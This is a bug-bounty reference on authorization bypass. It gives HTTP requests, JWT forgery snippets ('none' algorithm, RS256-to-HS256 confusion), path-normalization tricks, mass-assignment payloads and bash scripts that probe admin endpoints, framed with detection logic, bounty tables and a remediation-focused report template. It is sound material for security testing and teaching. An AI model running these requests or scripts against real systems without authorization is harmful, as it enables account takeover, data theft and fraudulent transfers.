# Authorization Bypass Patterns - Complete Reference

## Overview

Authorization bypass vulnerabilities occur when an application fails to properly enforce access controls, allowing attackers to access resources or perform actions beyond their intended permissions. These are consistently among the highest-paying bug bounty findings.

**Bounty Range**: $500 - $25,000+ (critical privilege escalation to admin can exceed $50,000)

---

## 1. Horizontal Privilege Escalation

### 1.1 Parameter-Based Access Control Bypass

**Pattern**: Application uses user-controllable parameters to determine data ownership.

#### Query Parameter Manipulation

```http
# Original request (own profile)
GET /api/users/profile?user_id=1001 HTTP/1.1
Authorization: Bearer <token_user_1001>

# Attack: change user_id to another user
GET /api/users/profile?user_id=1002 HTTP/1.1
Authorization: Bearer <token_user_1001>
```

#### Path Parameter Manipulation

```http
# Original
GET /api/users/me/orders HTTP/1.1

# Attack: replace 'me' with victim ID
GET /api/users/1002/orders HTTP/1.1

# Attack: numeric ID enumeration
GET /api/v1/accounts/10001/statements HTTP/1.1
GET /api/v1/accounts/10002/statements HTTP/1.1

# Attack: UUID guessing (if leaked elsewhere)
GET /api/users/a1b2c3d4-e5f6-7890-abcd-ef1234567890/profile HTTP/1.1
```

#### POST Body Parameter Manipulation

```http
POST /api/transfer HTTP/1.1
Content-Type: application/json
Authorization: Bearer <token_user_A>

{
  "from_account": "ATTACKER_ID",
  "to_account": "EXTERNAL",
  "amount": 100,
  "owner_id": "VICTIM_ID"    <-- manipulate this
}
```

### 1.2 Tenant Isolation Bypass

**Pattern**: Multi-tenant applications fail to enforce tenant boundaries.

```http
# Original: access own org's data
GET /api/org/org-001/employees HTTP/1.1
X-Tenant-ID: org-001
Authorization: Bearer <token_org001_user>

# Attack 1: change path
GET /api/org/org-002/employees HTTP/1.1
X-Tenant-ID: org-001
Authorization: Bearer <token_org001_user>

# Attack 2: change header
GET /api/org/org-001/employees HTTP/1.1
X-Tenant-ID: org-002
Authorization: Bearer <token_org001_user>

# Attack 3: change both
GET /api/org/org-002/employees HTTP/1.1
X-Tenant-ID: org-002
Authorization: Bearer <token_org001_user>

# Attack 4: subdomain-based tenant with cookie reuse
# Login at tenant-a.app.com, copy cookies, access tenant-b.app.com
```

### 1.3 HTTP Method Tampering

**Pattern**: Authorization checks only on specific HTTP methods.

```http
# GET is authorized (read-only)
GET /api/users/1001/profile HTTP/1.1     -> 200 OK

# PUT bypasses read-only restriction
PUT /api/users/1001/profile HTTP/1.1
Content-Type: application/json
{"email": "attacker@evil.com"}           -> 200 OK (should be 403)

# PATCH as alternative
PATCH /api/users/1001/profile HTTP/1.1
Content-Type: application/json
{"phone": "+1234567890"}                 -> 200 OK

# DELETE for resource destruction
DELETE /api/users/1001/documents/555 HTTP/1.1  -> 200 OK

# Method override headers (when actual method is blocked)
POST /api/users/1001/profile HTTP/1.1
X-HTTP-Method-Override: PUT
X-Method-Override: DELETE
X-HTTP-Method: PATCH
```

### 1.4 Mass Assignment / Object Injection

**Pattern**: Application binds user input directly to internal objects without filtering.

```http
# Normal profile update
PUT /api/users/me HTTP/1.1
Content-Type: application/json
{
  "name": "John",
  "bio": "Developer"
}

# Attack: inject privileged fields
PUT /api/users/me HTTP/1.1
Content-Type: application/json
{
  "name": "John",
  "bio": "Developer",
  "role": "admin",
  "is_admin": true,
  "org_id": "different-org",
  "permissions": ["read", "write", "admin"],
  "email_verified": true,
  "account_type": "premium",
  "credit_balance": 99999,
  "is_staff": true,
  "group_ids": [1, 2, 3],
  "tenant_id": "victim-tenant"
}
```

**Field Discovery Techniques**:

```bash
# 1. Check registration response for hidden fields
curl -s https://target.com/api/users/me | jq 'keys'

# 2. Check API docs / OpenAPI spec
curl -s https://target.com/api/docs
curl -s https://target.com/swagger.json
curl -s https://target.com/openapi.json

# 3. Check GraphQL schema for all object fields
curl -s -X POST https://target.com/graphql \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ __type(name: \"User\") { fields { name type { name } } } }"}'

# 4. Error-based discovery: send invalid type to trigger error messages
curl -s -X PUT https://target.com/api/users/me \
  -H 'Content-Type: application/json' \
  -d '{"role": 12345}'
# May return: "role must be one of: user, moderator, admin"
```

---

## 2. Vertical Privilege Escalation

### 2.1 Direct Admin Endpoint Access

**Pattern**: Admin functionality accessible without proper role validation.

```bash
# Common admin paths to test
ADMIN_PATHS=(
  "/admin"
  "/admin/dashboard"
  "/admin/users"
  "/admin/settings"
  "/internal"
  "/internal/api"
  "/dashboard"
  "/manage"
  "/management"
  "/api/admin"
  "/api/v1/admin"
  "/api/internal"
  "/api/backoffice"
  "/api/staff"
  "/debug"
  "/actuator"
  "/actuator/env"
  "/console"
  "/_admin"
  "/wp-admin"
  "/administrator"
)

# Test each path with regular user token
for path in "${ADMIN_PATHS[@]}"; do
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    -H "Authorization: Bearer $USER_TOKEN" \
    "https://target.com${path}")
  echo "$path -> $status"
done
```

#### API Version Bypass

```http
# v2 has auth checks
GET /api/v2/admin/users HTTP/1.1    -> 403 Forbidden

# v1 might not
GET /api/v1/admin/users HTTP/1.1    -> 200 OK

# or unreleased v3
GET /api/v3/admin/users HTTP/1.1    -> 200 OK
```

#### Path Normalization Bypass

```http
# Direct access blocked
GET /admin/users HTTP/1.1           -> 403

# Path traversal bypass
GET /public/../admin/users HTTP/1.1 -> 200
GET /admin/./users HTTP/1.1         -> 200
GET //admin/users HTTP/1.1          -> 200
GET /Admin/Users HTTP/1.1           -> 200  (case sensitivity)
GET /admin%2fusers HTTP/1.1         -> 200  (URL encoding)
GET /admin/users; HTTP/1.1          -> 200  (semicolon)
GET /admin/users%00 HTTP/1.1        -> 200  (null byte)
GET /.;/admin/users HTTP/1.1        -> 200  (Spring specific)
GET /admin/users..;/ HTTP/1.1       -> 200  (Tomcat specific)
```

### 2.2 Role/Claim Tampering

#### JWT Role Manipulation

```bash
# Decode JWT
echo "$JWT" | cut -d. -f2 | base64 -d 2>/dev/null | jq .

# Original payload
# {"sub":"1001","role":"user","iat":1700000000}

# Attack 1: Change role claim
# New payload: {"sub":"1001","role":"admin","iat":1700000000}

# If using algorithm confusion (RS256 -> HS256)
python3 -c "
import jwt
token = jwt.encode(
    {'sub': '1001', 'role': 'admin', 'iat': 1700000000},
    open('public_key.pem').read(),  # use public key as HMAC secret
    algorithm='HS256'
)
print(token)
"

# If using none algorithm
python3 -c "
import base64, json
header = base64.urlsafe_b64encode(json.dumps({'alg':'none','typ':'JWT'}).encode()).rstrip(b'=')
payload = base64.urlsafe_b64encode(json.dumps({'sub':'1001','role':'admin'}).encode()).rstrip(b'=')
print(f'{header.decode()}.{payload.decode()}.')
"
```

#### Cookie-Based Role Manipulation

```http
# Original
GET /dashboard HTTP/1.1
Cookie: session=abc123; role=user; is_admin=0

# Attack
GET /dashboard HTTP/1.1
Cookie: session=abc123; role=admin; is_admin=1
```

### 2.3 Forced Browsing / Functional Level Access Control

**Pattern**: UI hides admin functions but API responds to any authenticated user.

```bash
# Step 1: Login as admin, capture all API calls (browser devtools / Burp)
# Admin-only endpoints discovered:
# POST /api/users/create
# DELETE /api/users/{id}
# PUT /api/settings/global
# GET /api/audit-log
# POST /api/export/all-data

# Step 2: Replay with regular user token
curl -X POST https://target.com/api/users/create \
  -H "Authorization: Bearer $REGULAR_USER_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"username":"newadmin","role":"admin","password":"test123"}'

# Step 3: Check if action succeeded
curl https://target.com/api/users?search=newadmin \
  -H "Authorization: Bearer $REGULAR_USER_TOKEN"
```

### 2.4 Response Manipulation (Client-Side Enforcement)

**Pattern**: Authorization decision made client-side based on API response.

```json
// API response that controls UI rendering
{
  "user": {
    "id": 1001,
    "name": "Regular User",
    "isAdmin": false,        // <-- client uses this to show/hide admin menu
    "permissions": ["read"],  // <-- client uses this to enable/disable buttons
    "features": {
      "canExport": false,
      "canDelete": false,
      "canManageUsers": false
    }
  }
}
```

**Testing**: Use Burp Suite's "Match and Replace" or browser extension to modify responses:
- Change `"isAdmin": false` to `"isAdmin": true`
- Add `"admin"` to permissions array
- If additional admin-only API calls work, the vulnerability is server-side

---

## 3. Authorization Logic Flaws

### 3.1 OR Condition Abuse

**Pattern**: Authorization uses OR logic where AND is required.

```
# Intended: user must be owner AND have edit permission
# Implemented: user must be owner OR have edit permission

# Attack: get edit permission on any resource (even if not owner)
# by satisfying only one condition
```

```http
# Example: file sharing with permission levels
# User A shares file with User B as "viewer"
# User B can edit because check is: is_owner(user) OR has_any_permission(user, file)
PUT /api/files/123/content HTTP/1.1
Authorization: Bearer <token_userB>
Content-Type: application/json
{"content": "modified by viewer"}
```

### 3.2 Negation Logic / Blocklist Gaps

**Pattern**: Authorization uses blocklist instead of allowlist.

```python
# Vulnerable: blocklist approach
BLOCKED_ADMIN_PATHS = ['/admin', '/admin/users', '/admin/settings']

def check_access(path, user):
    if path in BLOCKED_ADMIN_PATHS and not user.is_admin:
        return False
    return True

# Bypass: path not in blocklist
# /admin/export       -> not blocked
# /admin/users/       -> trailing slash, not blocked
# /admin/Users        -> case difference, not blocked
# /ADMIN              -> uppercase, not blocked
```

### 3.3 Time-Based Authorization Bypass

**Pattern**: Expired tokens or time-limited permissions still accepted.

```bash
# Test 1: Use expired JWT
# Decode and check exp claim
echo "$JWT" | cut -d. -f2 | base64 -d 2>/dev/null | jq '.exp | todate'

# If expired, try using it anyway
curl -H "Authorization: Bearer $EXPIRED_JWT" https://target.com/api/data

# Test 2: Trial period bypass
# Create account, use trial features, let trial expire
# Check if API still responds to feature requests
curl -H "Authorization: Bearer $EXPIRED_TRIAL_TOKEN" \
  https://target.com/api/premium/feature

# Test 3: Revoked access still works
# User removed from organization but token still valid
# Deleted user's token still accepted
```

### 3.4 Multi-Step Authorization Skip

**Pattern**: Multi-step workflows only check authorization at certain steps.

```http
# Normal flow:
# Step 1: POST /api/transfer/init    (creates transfer, checks balance)
# Step 2: POST /api/transfer/confirm  (sends OTP)
# Step 3: POST /api/transfer/execute  (executes transfer with OTP)

# Attack: skip to step 3 with crafted transfer_id
POST /api/transfer/execute HTTP/1.1
Content-Type: application/json
{
  "transfer_id": "crafted-or-guessed-id",
  "otp": "000000"
}
# May bypass balance check from step 1

# Attack: go from step 1 directly to step 3
POST /api/transfer/init HTTP/1.1
Content-Type: application/json
{"to": "attacker", "amount": 10000}
# Response: {"transfer_id": "txn-abc123"}

POST /api/transfer/execute HTTP/1.1
Content-Type: application/json
{"transfer_id": "txn-abc123"}
# Skipped OTP verification
```

### 3.5 State Confusion

**Pattern**: Application confuses authentication state with authorization state.

```http
# Authenticated but unauthorized user can perform actions
# because the check is: is_authenticated(user) instead of: has_permission(user, action)

# Any authenticated user can access any organization's billing
GET /api/billing/invoices HTTP/1.1
Authorization: Bearer <any_valid_token>
X-Org-Id: victim-org-id
```

---

## 4. Detection Logic

### 4.1 Automated Detection Flow

```
1. ENDPOINT DISCOVERY
   ├── Crawl application as admin user
   ├── Capture all API endpoints + methods + parameters
   ├── Identify endpoints with IDs/references (user_id, org_id, doc_id)
   └── Map endpoint → required permission level

2. HORIZONTAL BYPASS DETECTION
   ├── For each endpoint with user-specific data:
   │   ├── Request with User A's token + User A's resource → should succeed
   │   ├── Request with User A's token + User B's resource → should fail (403/404)
   │   └── If succeeds → HORIZONTAL BYPASS FOUND
   └── Test parameter sources: path, query, body, headers

3. VERTICAL BYPASS DETECTION
   ├── For each admin-only endpoint:
   │   ├── Request with admin token → should succeed (200)
   │   ├── Request with regular user token → should fail (403)
   │   ├── Request with no token → should fail (401)
   │   └── If regular user succeeds → VERTICAL BYPASS FOUND
   └── Test method variations: GET, POST, PUT, PATCH, DELETE, OPTIONS

4. MASS ASSIGNMENT DETECTION
   ├── GET user object → note all fields
   ├── PUT/PATCH with extra privileged fields
   ├── GET user object again → check if fields were updated
   └── If privileged field changed → MASS ASSIGNMENT FOUND
```

### 4.2 Response Comparison Heuristics

```python
def detect_authz_bypass(response_authorized, response_unauthorized):
    """Compare responses to detect authorization bypass."""

    # Clear bypass: same status code and similar body
    if (response_unauthorized.status_code == response_authorized.status_code and
        response_unauthorized.status_code == 200):

        # Check body similarity
        if similar(response_authorized.body, response_unauthorized.body, threshold=0.8):
            return "LIKELY_BYPASS"

    # Partial bypass: 200 but different content
    if response_unauthorized.status_code == 200:
        if len(response_unauthorized.body) > 100:  # non-trivial response
            return "POSSIBLE_BYPASS"

    # Information leak in error: 403 but with data
    if response_unauthorized.status_code == 403:
        if contains_pii(response_unauthorized.body):
            return "INFO_LEAK_IN_ERROR"

    # Method-dependent: different methods get different results
    # (handled by testing all methods separately)

    return "PROPERLY_DENIED"
```

---

## 5. Test Procedure Templates

### 5.1 Horizontal Access Control Test

```bash
#!/bin/bash
# Horizontal access control test
TARGET="https://target.com"
USER_A_TOKEN="<token_a>"
USER_B_TOKEN="<token_b>"
USER_A_ID="1001"
USER_B_ID="1002"

ENDPOINTS=(
  "GET /api/users/{id}/profile"
  "GET /api/users/{id}/orders"
  "GET /api/users/{id}/documents"
  "PUT /api/users/{id}/settings"
  "DELETE /api/users/{id}/data"
)

echo "=== Horizontal Privilege Escalation Test ==="

for endpoint in "${ENDPOINTS[@]}"; do
  METHOD=$(echo "$endpoint" | cut -d' ' -f1)
  PATH_TEMPLATE=$(echo "$endpoint" | cut -d' ' -f2)

  # User A accessing User B's resources
  PATH_ACTUAL=$(echo "$PATH_TEMPLATE" | sed "s/{id}/$USER_B_ID/")

  STATUS=$(curl -s -o /tmp/authz_response.json -w "%{http_code}" \
    -X "$METHOD" \
    -H "Authorization: Bearer $USER_A_TOKEN" \
    "${TARGET}${PATH_ACTUAL}")

  BODY_SIZE=$(wc -c < /tmp/authz_response.json)

  if [ "$STATUS" = "200" ] && [ "$BODY_SIZE" -gt 50 ]; then
    echo "[VULN] $METHOD $PATH_ACTUAL -> $STATUS (${BODY_SIZE}B) - POSSIBLE BYPASS"
  elif [ "$STATUS" = "403" ] || [ "$STATUS" = "404" ]; then
    echo "[OK]   $METHOD $PATH_ACTUAL -> $STATUS - Properly denied"
  else
    echo "[???]  $METHOD $PATH_ACTUAL -> $STATUS (${BODY_SIZE}B) - Investigate"
  fi
done
```

### 5.2 Vertical Access Control Test

```bash
#!/bin/bash
# Vertical privilege escalation test
TARGET="https://target.com"
ADMIN_TOKEN="<admin_token>"
USER_TOKEN="<regular_user_token>"

echo "=== Phase 1: Discover admin endpoints ==="
# Use admin token to find admin-only functionality
# (manual step: browse as admin with Burp proxy)

ADMIN_ENDPOINTS=(
  "GET /api/admin/users"
  "POST /api/admin/users/create"
  "GET /api/admin/settings"
  "PUT /api/admin/settings"
  "GET /api/admin/audit-log"
  "POST /api/admin/export"
  "DELETE /api/admin/users/9999"
  "GET /api/internal/metrics"
  "GET /api/internal/debug"
)

echo "=== Phase 2: Test with regular user token ==="

for endpoint in "${ADMIN_ENDPOINTS[@]}"; do
  METHOD=$(echo "$endpoint" | cut -d' ' -f1)
  PATH=$(echo "$endpoint" | cut -d' ' -f2)

  # Test with admin token (baseline)
  ADMIN_STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    -X "$METHOD" \
    -H "Authorization: Bearer $ADMIN_TOKEN" \
    "${TARGET}${PATH}")

  # Test with regular user token
  USER_STATUS=$(curl -s -o /tmp/vert_response.json -w "%{http_code}" \
    -X "$METHOD" \
    -H "Authorization: Bearer $USER_TOKEN" \
    "${TARGET}${PATH}")

  # Test with no authentication
  NOAUTH_STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    -X "$METHOD" \
    "${TARGET}${PATH}")

  echo "$METHOD $PATH | admin=$ADMIN_STATUS | user=$USER_STATUS | noauth=$NOAUTH_STATUS"

  if [ "$ADMIN_STATUS" = "200" ] && [ "$USER_STATUS" = "200" ]; then
    echo "  ^^^ [VULN] Regular user can access admin endpoint!"
  fi
  if [ "$ADMIN_STATUS" = "200" ] && [ "$NOAUTH_STATUS" = "200" ]; then
    echo "  ^^^ [CRITICAL] No authentication required for admin endpoint!"
  fi
done
```

### 5.3 Mass Assignment Test

```bash
#!/bin/bash
# Mass assignment test
TARGET="https://target.com"
TOKEN="<regular_user_token>"

echo "=== Mass Assignment Test ==="

# Step 1: Get current user object
echo "--- Current user state ---"
curl -s -H "Authorization: Bearer $TOKEN" \
  "${TARGET}/api/users/me" | jq .

# Step 2: Try to update privileged fields
PAYLOADS=(
  '{"role":"admin"}'
  '{"is_admin":true}'
  '{"isAdmin":true}'
  '{"admin":true}'
  '{"permissions":["admin","read","write","delete"]}'
  '{"account_type":"premium"}'
  '{"org_id":"different-org-id"}'
  '{"email_verified":true}'
  '{"is_staff":true}'
  '{"credit_balance":99999}'
  '{"plan":"enterprise"}'
)

for payload in "${PAYLOADS[@]}"; do
  echo "--- Testing: $payload ---"
  curl -s -X PUT \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "$payload" \
    "${TARGET}/api/users/me" | jq .
done

# Step 3: Check if anything changed
echo "--- User state after tests ---"
curl -s -H "Authorization: Bearer $TOKEN" \
  "${TARGET}/api/users/me" | jq .
```

---

## 6. Bounty Ranges

| Vulnerability Type | Typical Bounty | Severity |
|---|---|---|
| Horizontal IDOR (read PII) | $500 - $3,000 | Medium-High |
| Horizontal IDOR (modify data) | $1,000 - $5,000 | High |
| Vertical to admin (read) | $2,000 - $10,000 | High |
| Vertical to admin (write) | $5,000 - $25,000 | Critical |
| Mass assignment (role to admin) | $3,000 - $15,000 | Critical |
| Tenant isolation bypass | $5,000 - $25,000 | Critical |
| Multi-step auth skip (financial) | $5,000 - $20,000 | Critical |
| Full account takeover via authz | $10,000 - $50,000+ | Critical |

---

## 7. Report Template

```
Title: [Horizontal/Vertical] Authorization Bypass in [endpoint] Allows [action]

## Summary
A [horizontal/vertical] privilege escalation vulnerability exists in the
[endpoint] endpoint that allows [attacker role] to [impact description].

## Severity
[Critical/High] - CVSS: X.X

## Steps to Reproduce
1. Create two accounts: User A (attacker) and User B (victim)
2. Authenticate as User A, obtain token
3. Send the following request with User A's token but User B's resource ID:
   [HTTP request]
4. Observe that User B's data is returned/modified

## Impact
- [Describe what data is exposed/modifiable]
- [Number of affected users if known]
- [Business impact]

## Remediation
- Implement server-side authorization checks on every request
- Verify resource ownership against the authenticated user's session
- Use allowlist for Mass Assignment protection
- Add integration tests for authorization boundaries
```
